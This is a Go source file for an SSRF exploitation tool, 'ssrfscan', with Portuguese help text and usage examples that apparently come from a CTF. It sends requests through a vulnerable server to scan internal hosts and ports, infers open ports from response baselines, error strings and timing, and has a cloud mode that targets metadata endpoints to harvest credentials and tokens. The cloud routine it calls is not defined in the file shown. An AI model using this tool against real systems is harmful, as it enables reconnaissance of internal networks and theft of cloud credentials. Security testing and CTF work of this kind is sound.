package main

import (
	"bufio"
	"context"
	"crypto/sha1"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/signal"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const version = "1.0"

const toolName = "ssrfscan"

type evt map[string]any

var (
	jsonOut bool
	jsonMu  sync.Mutex
	jsonW   *bufio.Writer
	jsonEnc *json.Encoder
	jsonN   int
)

func emit(kind string, fields evt) {
	if !jsonOut {
		return
	}
	fields["kind"] = kind
	fields["tool"] = toolName
	jsonMu.Lock()
	defer jsonMu.Unlock()
	if kind != "begin" && kind != "end" && kind != "log" {
		jsonN++
	}
	jsonEnc.Encode(fields)
	jsonW.Flush()
}

func jsonCount() int {
	jsonMu.Lock()
	defer jsonMu.Unlock()
	return jsonN
}

type options struct {
	url         string
	method      string
	body        string
	headers     []string
	cookies     string
	target      string
	hosts       []string
	ports       []int
	closedStr   string
	openStr     string
	concurrency int
	timeout     time.Duration
	delay       time.Duration
	timeOracle  bool
	verbose     bool
	showAll     bool
	cloud       bool
	outFile     string
}

type finding struct {
	Host     string `json:"host"`
	Port     int    `json:"port"`
	Evidence string `json:"evidence"`
	Status   int    `json:"status"`
	Length   int    `json:"length"`
	Millis   int64  `json:"millis"`
	Snippet  string `json:"snippet,omitempty"`
}

func usage() {
	fmt.Fprintf(os.Stderr, `ssrfscan %s — varre portas/hosts internos através de um SSRF

USO
  ssrfscan -u '<url-com-PORT>' [-p <portas>] [opções]

ALVO
  -u <url>         URL do SSRF com os marcadores PORT e/ou HOST. Exemplos:
                     'http://alvo:8080/cors?url=http://127.0.0.1:PORT/'
                     'http://alvo/fetch?u=http://HOST:PORT/'
  -target <ip>     valor para o marcador HOST                    (padrão: 127.0.0.1)
  -hosts <spec>    varre vários hosts: CIDR (172.18.0.0/29) ou lista separada por vírgula
  -p <portas>      "-" = 1-65535; "1-1024"; "80,443,6379"        (padrão: 1-1024 + comuns)
  -X <método>      método HTTP da requisição externa             (padrão: GET)
  -d <corpo>       corpo (pode conter PORT/HOST) — usa POST se -X não for dado
  -H <"K: V">      header extra, repetível
  -b <cookies>     header Cookie

ORÁCULO (como saber que a porta interna respondeu)
  Sem flag, calibra sozinho: consulta 3 portas altas aleatórias (certamente fechadas),
  guarda status+tamanho+hash do corpo e reporta tudo que divergir dessa baseline.
  -closed <texto>  texto que aparece quando a porta interna está FECHADA
                   (ex.: -closed "fetch failed" — o oráculo usado na ctf-05)
  -open <texto>    texto que só aparece quando a porta está ABERTA
  -time            usa também o TEMPO: porta aberta não-HTTP costuma travar até o timeout
  -all             mostra todas as respostas, inclusive as iguais à baseline

MODO CLOUD (o alvo mais valioso atrás de um SSRF: os metadados da nuvem)
  -cloud           em vez de varrer portas, passa pelo template um catálogo de
                   endpoints de metadados (AWS IMDSv1 + IPv6, Alibaba, DigitalOcean,
                   OCI v1, GCP legado v1beta1, kubelet) e flagra credencial/token.
                   Exige o marcador URL no -u (o SSRF tem de aceitar uma URL inteira):
                     'http://alvo/fetch?u=URL'
                   Detecta por MARCA (todas têm de aparecer), sem falso positivo.
                   Limite honesto: IMDSv2, GCP e Azure exigem que a requisição
                   INTERNA leve método/cabeçalho, o que um SSRF de parâmetro-de-URL
                   não controla — para esses o modo só prova que o serviço está
                   ALCANÇÁVEL (pela mensagem de erro dele).

DESEMPENHO
  -c <n>           requisições simultâneas                       (padrão: 20)
  -timeout <s>     timeout por requisição                        (padrão: 10)
  -delay <dur>     atraso entre requisições (ex.: 50ms)          (padrão: 0)
  -v               mostra cada tentativa
  -o <arquivo>     grava os achados em JSON
  -json            eventos NDJSON em stdout (contrato do motor, EVENTOS.md);
                   a saída de texto some do stdout, o progresso segue no stderr
  -h, --help       esta ajuda

EXEMPLOS
  # o caso da ctf-05: /cors do MagicMirror como proxy para o loopback
  ssrfscan -u 'http://172.20.11.5:8080/cors?url=http://127.0.0.1:PORT/' \
           -closed "fetch failed" -c 20

  # varredura completa do loopback com oráculo automático
  ssrfscan -u 'http://alvo/proxy?url=http://127.0.0.1:PORT/' -p - -c 40 -o logs/47-ssrf-portscan-full.json

  # mapear a rede docker inteira (host + porta) por trás do SSRF
  ssrfscan -u 'http://alvo/fetch?u=http://HOST:PORT/' -hosts 172.18.0.0/29 \
           -p 22,80,443,3306,5432,6379,8080,9200,27017

  # SSRF por POST JSON, com oráculo de tempo
  ssrfscan -u http://alvo/api/import -X POST -d '{"url":"http://127.0.0.1:PORT/"}' \
           -H "Content-Type: application/json" -time

  # metadados da nuvem atrás do SSRF (o marcador URL recebe cada endpoint)
  ssrfscan -cloud -u 'http://alvo/fetch?u=URL'
`, version)
}

func die(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "ssrfscan: "+format+"\n", a...)
	fmt.Fprintln(os.Stderr, `tente "ssrfscan -h"`)
	os.Exit(2)
}

func parseArgs(argv []string) *options {
	o := &options{method: "GET", target: "127.0.0.1", concurrency: 20, timeout: 10 * time.Second}
	var portSpec, hostSpec string
	next := func(i *int, name string) string {
		if *i+1 >= len(argv) {
			die("a opção %s exige um valor", name)
		}
		*i++
		return argv[*i]
	}
	for i := 0; i < len(argv); i++ {
		switch a := argv[i]; a {
		case "-h", "--help":
			usage()
			os.Exit(0)
		case "-u":
			o.url = next(&i, a)
		case "-target":
			o.target = next(&i, a)
		case "-hosts":
			hostSpec = next(&i, a)
		case "-p":
			portSpec = next(&i, a)
		case "-X":
			o.method = strings.ToUpper(next(&i, a))
		case "-d":
			o.body = next(&i, a)
			if o.method == "GET" {
				o.method = "POST"
			}
		case "-H":
			o.headers = append(o.headers, next(&i, a))
		case "-b":
			o.cookies = next(&i, a)
		case "-closed":
			o.closedStr = next(&i, a)
		case "-open":
			o.openStr = next(&i, a)
		case "-time":
			o.timeOracle = true
		case "-all":
			o.showAll = true
		case "-cloud":
			o.cloud = true
		case "-c":
			o.concurrency, _ = strconv.Atoi(next(&i, a))
		case "-timeout":
			v, _ := strconv.Atoi(next(&i, a))
			o.timeout = time.Duration(v) * time.Second
		case "-delay":
			d, err := time.ParseDuration(next(&i, a))
			if err != nil {
				die("-delay inválido: %v", err)
			}
			o.delay = d
		case "-v":
			o.verbose = true
		case "-o":
			o.outFile = next(&i, a)
		case "-json", "--json":
			jsonOut = true
		default:
			die("opção desconhecida: %s", a)
		}
	}
	if o.url == "" {
		usage()
		fmt.Fprintln(os.Stderr, "\nssrfscan: falta -u")
		os.Exit(2)
	}
	if o.cloud {
		if !strings.Contains(o.url+o.body, "URL") {
			die("-cloud precisa do marcador URL no -u (ou -d): ex. 'http://alvo/fetch?u=URL'")
		}
	} else if !strings.Contains(o.url+o.body, "PORT") && !strings.Contains(o.url+o.body, "HOST") {
		die("a URL (ou o corpo) precisa conter o marcador PORT e/ou HOST")
	}
	o.ports = parsePorts(portSpec)
	o.hosts = parseHosts(hostSpec, o.target)
	if o.concurrency < 1 {
		o.concurrency = 1
	}
	return o
}

func parsePorts(spec string) []int {
	if spec == "" {
		out := make([]int, 0, 1080)
		for p := 1; p <= 1024; p++ {
			out = append(out, p)
		}
		return append(out, 1080, 1337, 1880, 2375, 2376, 3000, 3001, 3306, 4000, 4200,
			5000, 5173, 5432, 5601, 6379, 7860, 8000, 8008, 8080, 8081, 8088, 8443,
			8888, 9000, 9090, 9200, 9300, 11211, 11434, 15672, 27017, 50000)
	}
	seen := map[int]bool{}
	var out []int
	add := func(p int) {
		if p >= 1 && p <= 65535 && !seen[p] {
			seen[p] = true
			out = append(out, p)
		}
	}
	if spec == "-" || spec == "all" {
		for p := 1; p <= 65535; p++ {
			add(p)
		}
		return out
	}
	for _, part := range strings.Split(spec, ",") {
		part = strings.TrimSpace(part)
		if lo, hi, ok := strings.Cut(part, "-"); ok {
			a, e1 := strconv.Atoi(strings.TrimSpace(lo))
			b, e2 := strconv.Atoi(strings.TrimSpace(hi))
			if e1 != nil || e2 != nil {
				die("intervalo inválido: %q", part)
			}
			for p := a; p <= b; p++ {
				add(p)
			}
			continue
		}
		v, err := strconv.Atoi(part)
		if err != nil {
			die("porta inválida: %q", part)
		}
		add(v)
	}
	return out
}

func parseHosts(spec, fallback string) []string {
	if spec == "" {
		return []string{fallback}
	}
	if strings.Contains(spec, "/") {
		ip, ipnet, err := net.ParseCIDR(spec)
		if err != nil {
			die("-hosts: %v", err)
		}
		var out []string
		for cur := ip.Mask(ipnet.Mask).To4(); cur != nil && ipnet.Contains(cur); cur = nextIP(cur) {
			out = append(out, cur.String())
		}
		return out
	}
	var out []string
	for _, h := range strings.Split(spec, ",") {
		if h = strings.TrimSpace(h); h != "" {
			out = append(out, h)
		}
	}
	return out
}

func nextIP(ip net.IP) net.IP {
	out := make(net.IP, len(ip))
	copy(out, ip)
	for i := len(out) - 1; i >= 0; i-- {
		out[i]++
		if out[i] != 0 {
			break
		}
	}
	return out
}

type probeResult struct {
	url     string
	status  int
	length  int
	hash    string
	body    string
	elapsed time.Duration
	err     error
}

type scanner struct {
	o        *options
	client   *http.Client
	baseline []probeResult
	baseMS   int64
	hits     []finding
	mu       sync.Mutex
	done     int64
	rate     atomic.Int64
}

func (s *scanner) probe(ctx context.Context, host string, port int) probeResult {
	rep := strings.NewReplacer("PORT", strconv.Itoa(port), "HOST", host)
	return s.probeReplacer(ctx, rep)
}

func (s *scanner) probeReplacer(ctx context.Context, rep *strings.Replacer) probeResult {
	target := rep.Replace(s.o.url)
	var rdr io.Reader
	if s.o.body != "" {
		rdr = strings.NewReader(rep.Replace(s.o.body))
	}
	req, err := http.NewRequestWithContext(ctx, s.o.method, target, rdr)
	if err != nil {
		return probeResult{url: target, err: err}
	}
	req.Header.Set("User-Agent", "ssrfscan/"+version)
	for _, h := range s.o.headers {
		if k, v, ok := strings.Cut(rep.Replace(h), ":"); ok {
			req.Header.Set(strings.TrimSpace(k), strings.TrimSpace(v))
		}
	}
	if s.o.cookies != "" {
		req.Header.Set("Cookie", s.o.cookies)
	}
	t0 := time.Now()
	resp, err := s.client.Do(req)
	if err != nil {
		return probeResult{url: target, err: err, elapsed: time.Since(t0)}
	}
	defer resp.Body.Close()
	data, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	sum := sha1.Sum(normalize(data))
	return probeResult{
		url: target, status: resp.StatusCode, length: len(data), hash: hex.EncodeToString(sum[:]),
		body: string(data), elapsed: time.Since(t0),
	}
}

func normalize(b []byte) []byte {
	out := make([]byte, 0, len(b))
	for _, c := range b {
		if c >= '0' && c <= '9' {
			continue
		}
		out = append(out, c)
	}
	return out
}

func (s *scanner) calibrate(ctx context.Context, host string) {
	for _, p := range []int{58731, 61237, 64919} {
		r := s.probe(ctx, host, p)
		if r.err != nil {
			continue
		}
		s.baseline = append(s.baseline, r)
		if ms := r.elapsed.Milliseconds(); ms > s.baseMS {
			s.baseMS = ms
		}
	}
	if len(s.baseline) == 0 {
		fmt.Fprintln(os.Stderr, "[!] baseline não obtida — o alvo não respondeu às portas de calibração")
		emit("log", evt{"lvl": "warn", "msg": "baseline não obtida — o alvo não respondeu às portas de calibração"})
		return
	}
	b := s.baseline[0]
	snippet := strings.TrimSpace(b.body)
	if len(snippet) > 80 {
		snippet = snippet[:80]
	}
	fmt.Fprintf(os.Stderr, "[*] baseline (porta fechada): status %d, %d bytes, %dms — %q\n",
		b.status, b.length, b.elapsed.Milliseconds(), snippet)
}

func (s *scanner) classify(r probeResult) string {
	o := s.o
	if r.err != nil {
		if o.timeOracle && r.elapsed > o.timeout-time.Second {
			return fmt.Sprintf("timeout %dms (porta prendeu a conexão)", r.elapsed.Milliseconds())
		}
		return ""
	}
	if r.status == http.StatusTooManyRequests || r.status == http.StatusServiceUnavailable ||
		r.status == 509 {
		s.rate.Add(1)
		return ""
	}
	if o.openStr != "" {
		if strings.Contains(r.body, o.openStr) {
			return "casou -open"
		}
		return ""
	}
	if o.closedStr != "" {
		if strings.Contains(r.body, o.closedStr) {
			return ""
		}
		return fmt.Sprintf("sem %q (status %d, %d bytes)", o.closedStr, r.status, r.length)
	}
	for _, b := range s.baseline {
		if b.hash == r.hash && b.status == r.status {
			if o.timeOracle && r.elapsed.Milliseconds() > s.baseMS*3+300 {
				return fmt.Sprintf("mesma resposta, porém %dms x %dms de baseline", r.elapsed.Milliseconds(), s.baseMS)
			}
			return ""
		}
	}
	if len(s.baseline) == 0 {
		return ""
	}
	return fmt.Sprintf("diferente da baseline (status %d, %d bytes)", r.status, r.length)
}

func main() {
	o := parseArgs(os.Args[1:])
	began := time.Now()
	if jsonOut {
		jsonW = bufio.NewWriter(os.Stdout)
		jsonEnc = json.NewEncoder(jsonW)
	}
	emit("begin", evt{"v": 1, "argv": os.Args[1:], "start": began.UTC().Format(time.RFC3339)})
	ctx, cancel := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancel()

	tr := &http.Transport{
		Proxy:               http.ProxyFromEnvironment,
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: true},
		MaxIdleConns:        o.concurrency * 2,
		MaxIdleConnsPerHost: o.concurrency * 2,
		MaxConnsPerHost:     o.concurrency * 2,
		IdleConnTimeout:     30 * time.Second,
		DialContext:         (&net.Dialer{Timeout: o.timeout, KeepAlive: 30 * time.Second}).DialContext,
	}
	s := &scanner{o: o, client: &http.Client{Transport: tr, Timeout: o.timeout,
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}}

	if o.cloud {
		fmt.Fprintf(os.Stderr, "ssrfscan %s :: modo cloud :: %s\n", version, o.url)
		s.varrerCloud(ctx)
		if o.outFile != "" {
			data, _ := json.MarshalIndent(map[string]any{
				"tool": "ssrfscan", "version": version, "mode": "cloud", "url": o.url, "findings": s.hits,
			}, "", "  ")
			if err := os.WriteFile(o.outFile, data, 0o644); err != nil {
				fmt.Fprintf(os.Stderr, "[!] -o: %v\n", err)
			}
		}
		fmt.Fprintf(os.Stderr, "[fim] %d endpoint(s) de metadados alcancado(s)\n", len(s.hits))
		end := evt{"ok": true, "count": jsonCount(), "dur_ms": time.Since(began).Milliseconds()}
		if ctx.Err() != nil {
			end["ok"], end["err"] = false, "interrompido por sinal"
		}
		emit("end", end)
		return
	}

	fmt.Fprintf(os.Stderr, "ssrfscan %s :: %s :: %d host(s) x %d porta(s) :: %d simultâneas\n",
		version, o.url, len(o.hosts), len(o.ports), o.concurrency)
	if o.closedStr == "" && o.openStr == "" {
		s.calibrate(ctx, o.hosts[0])
	}
	noOracle := o.closedStr == "" && o.openStr == "" && !o.timeOracle && len(s.baseline) == 0

	type job struct {
		host string
		port int
	}
	jobs := make(chan job, o.concurrency*2)
	var wg sync.WaitGroup
	start := time.Now()
	for i := 0; i < o.concurrency; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := range jobs {
				if ctx.Err() != nil {
					return
				}
				if o.delay > 0 {
					time.Sleep(o.delay)
				}
				r := s.probe(ctx, j.host, j.port)
				n := atomic.AddInt64(&s.done, 1)
				ev := s.classify(r)
				if o.verbose || (o.showAll && r.err == nil) {
					fmt.Fprintf(os.Stderr, "    %s:%d -> status %d, %d bytes, %dms %v\n",
						j.host, j.port, r.status, r.length, r.elapsed.Milliseconds(), r.err)
				}
				if ev == "" {
					continue
				}
				_ = n
				snippet := strings.Join(strings.Fields(r.body), " ")
				if len(snippet) > 120 {
					snippet = snippet[:120]
				}
				f := finding{Host: j.host, Port: j.port, Evidence: ev, Status: r.status,
					Length: r.length, Millis: r.elapsed.Milliseconds(), Snippet: snippet}
				s.mu.Lock()
				s.hits = append(s.hits, f)
				s.mu.Unlock()
				if !jsonOut {
					fmt.Printf("[+] %-15s %6d  %s\n", j.host, j.port, ev)
					if snippet != "" {
						fmt.Printf("                        %s\n", snippet)
					}
				}
				detail := ev
				if snippet != "" {
					detail += " | " + snippet
				}
				fe := evt{
					"ftype":  "ssrf-internal-port",
					"sev":    "med",
					"title":  fmt.Sprintf("porta interna %s:%d responde diferente pelo SSRF", j.host, j.port),
					"host":   j.host,
					"port":   j.port,
					"detail": detail,
				}
				if r.url != "" {
					fe["url"] = r.url
				}
				emit("finding", fe)
			}
		}()
	}
	go func() {
		defer close(jobs)
		for _, h := range o.hosts {
			for _, p := range o.ports {
				select {
				case jobs <- job{h, p}:
				case <-ctx.Done():
					return
				}
			}
		}
	}()

	stop := make(chan struct{})
	go func() {
		t := time.NewTicker(3 * time.Second)
		defer t.Stop()
		total := int64(len(o.hosts) * len(o.ports))
		for {
			select {
			case <-t.C:
				d := atomic.LoadInt64(&s.done)
				fmt.Fprintf(os.Stderr, "[*] %d/%d (%.0f/s)\n", d, total,
					float64(d)/time.Since(start).Seconds())
			case <-stop:
				return
			}
		}
	}()
	wg.Wait()
	close(stop)

	sort.Slice(s.hits, func(i, j int) bool {
		if s.hits[i].Host != s.hits[j].Host {
			return s.hits[i].Host < s.hits[j].Host
		}
		return s.hits[i].Port < s.hits[j].Port
	})
	fmt.Fprintf(os.Stderr, "[fim] %d resposta(s) divergente(s) em %.1fs\n",
		len(s.hits), time.Since(start).Seconds())
	if n := s.rate.Load(); n > 0 {
		msg := fmt.Sprintf("o proxy recusou %d sonda(s) com 429/503 — essas portas NÃO foram medidas; "+
			"repita com -c menor e -delay (ex.: -c 3 -delay 400ms)", n)
		fmt.Fprintf(os.Stderr, "[!] %s\n", msg)
		emit("log", evt{"lvl": "warn", "msg": msg})
		emit("finding", evt{"ftype": "ssrf-rate-limited", "sev": "info",
			"title": "varredura via SSRF incompleta por rate limit", "url": o.url,
			"detail": msg})
	}
	if len(s.hits) > 0 && !jsonOut {
		var list []string
		for _, h := range s.hits {
			list = append(list, strconv.Itoa(h.Port))
		}
		fmt.Printf("# portas internas candidatas: %s\n", strings.Join(uniq(list), ","))
	}
	if o.outFile != "" {
		data, _ := json.MarshalIndent(map[string]any{
			"tool": "ssrfscan", "version": version, "url": o.url,
			"hosts": o.hosts, "findings": s.hits,
		}, "", "  ")
		if err := os.WriteFile(o.outFile, data, 0o644); err != nil {
			fmt.Fprintf(os.Stderr, "[!] -o: %v\n", err)
		}
	}
	end := evt{"ok": true, "count": jsonCount(), "dur_ms": time.Since(began).Milliseconds()}
	switch {
	case ctx.Err() != nil:
		end["ok"], end["err"] = false, "interrompido por sinal"
	case noOracle:
		end["ok"], end["err"] = false, "sem oráculo: baseline não obtida e nenhum de -closed/-open/-time foi dado"
	}
	emit("end", end)
}

func uniq(in []string) []string {
	seen := map[string]bool{}
	var out []string
	for _, s := range in {
		if !seen[s] {
			seen[s] = true
			out = append(out, s)
		}
	}
	return out
}
